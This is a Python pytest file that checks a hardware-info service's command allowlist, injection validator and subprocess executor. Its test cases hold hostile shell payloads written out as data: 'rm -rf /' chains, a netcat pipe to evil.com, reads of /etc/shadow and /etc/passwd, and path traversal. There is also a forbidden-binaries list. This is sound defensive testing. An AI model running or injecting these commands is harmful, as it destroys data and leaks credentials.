"""Security validation tests proving arbitrary shell execution is impossible."""

from __future__ import annotations

import subprocess
from types import SimpleNamespace
from unittest.mock import patch

import pytest

from app.security.allowlist import (
    ALLOWLISTED_COMMANDS,
    SecurityViolationError,
    validate_block_device_name,
    validate_no_shell_injection,
)
from app.security.executor import SafeCommandExecutor
from app.tools.registry import ToolRegistry


@pytest.mark.parametrize(
    "payload",
    [
        "dmidecode; rm -rf /",
        "lscpu && whoami",
        "free | nc evil.com 4444",
        "$(cat /etc/shadow)",
        "`id`",
        "lsblk > /tmp/pwned",
        "../../etc/passwd",
        "/bin/sh",
        "get_cpu_info\nrm -rf /",
        "get_cpu_info\x00evil",
    ],
)
def test_shell_injection_payloads_rejected_by_validator(payload: str):
    with pytest.raises(SecurityViolationError):
        validate_no_shell_injection(payload, "tool_name")


@pytest.mark.parametrize(
    "bad_tool",
    [
        "run_bash",
        "exec_shell",
        "dmidecode; rm -rf /",
        "sudo apt install htop",
        "cat /etc/shadow",
        "python -c 'import os'",
    ],
)
def test_tool_registry_rejects_unauthorized_or_injected_tool_calls(bad_tool: str):
    registry = ToolRegistry()
    res = registry.execute_tool(bad_tool, {"refresh": False})
    assert res.status == "rejected"
    assert res.data == {}
    assert res.error_message


def test_tool_registry_rejects_extra_or_injected_arguments():
    registry = ToolRegistry()
    res1 = registry.execute_tool("get_cpu_info", {"cmd": "rm -rf /"})
    assert res1.status == "rejected"

    res2 = registry.execute_tool("get_memory_info", {"refresh": "; cat /etc/passwd"})
    assert res2.status == "rejected"


def test_block_device_validation():
    assert validate_block_device_name("nvme0n1") == "nvme0n1"
    assert validate_block_device_name("sda") == "sda"
    with pytest.raises(SecurityViolationError):
        validate_block_device_name("sda; rm -rf /")
    with pytest.raises(SecurityViolationError):
        validate_block_device_name("/dev/sda")


def test_safe_executor_rejects_unknown_command_id():
    executor = SafeCommandExecutor()
    with pytest.raises(SecurityViolationError):
        executor.run("arbitrary_shell_command")


def test_safe_executor_enforces_shell_false_timeout_and_output_cap(monkeypatch: pytest.MonkeyPatch):
    executor = SafeCommandExecutor(timeout_sec=2, max_output_bytes=64)
    monkeypatch.setattr("app.security.executor.os.name", "posix")
    monkeypatch.setattr("app.security.executor.resolve_trusted_binary", lambda spec: "/usr/bin/lscpu")

    # 1. Verify shell=False and fixed argv
    with patch("app.security.executor.subprocess.run") as mock_run:
        mock_run.return_value = SimpleNamespace(returncode=0, stdout=b"A" * 120, stderr=b"")
        res = executor.run("lscpu_json")
        assert res.status == "success"
        assert res.truncated is True
        assert len(res.stdout) == 64
        _, kwargs = mock_run.call_args
        assert kwargs["shell"] is False
        assert mock_run.call_args[0][0] == ["/usr/bin/lscpu", "-J"]

    # 2. Verify TimeoutExpired handling
    with patch("app.security.executor.subprocess.run", side_effect=subprocess.TimeoutExpired(cmd=["lscpu"], timeout=2)):
        res_to = executor.run("lscpu_json")
        assert res_to.status == "timeout"
        assert "timed out" in (res_to.error_message or "").lower()

    # 3. Verify permission_denied detection
    with patch("app.security.executor.subprocess.run") as mock_run:
        mock_run.return_value = SimpleNamespace(returncode=1, stdout=b"", stderr=b"/dev/mem: Permission denied")
        res_perm = executor.run("dmidecode_memory")
        assert res_perm.status == "permission_denied"

    # 4. Verify sudo blocked when disabled or unprivileged command
    res_sudo_disabled = executor.run("dmidecode_memory", use_sudo=True)
    assert res_sudo_disabled.status == "rejected"

    monkeypatch.setenv("NEXUS_ENABLE_SUDO_DMIDECODE", "true")
    from app.core.config import get_settings

    get_settings.cache_clear()
    res_sudo_nonroot_cmd = executor.run("lscpu_json", use_sudo=True)
    assert res_sudo_nonroot_cmd.status == "rejected"


def test_all_allowlisted_commands_are_read_only():
    forbidden_binaries = {"rm", "dd", "mkfs", "chmod", "chown", "apt", "yum", "dnf", "pacman", "sh", "bash", "zsh"}
    for cid, spec in ALLOWLISTED_COMMANDS.items():
        assert spec.binary_name not in forbidden_binaries, f"Unsafe binary in allowlist: {cid}"
        assert spec.timeout_sec <= 15
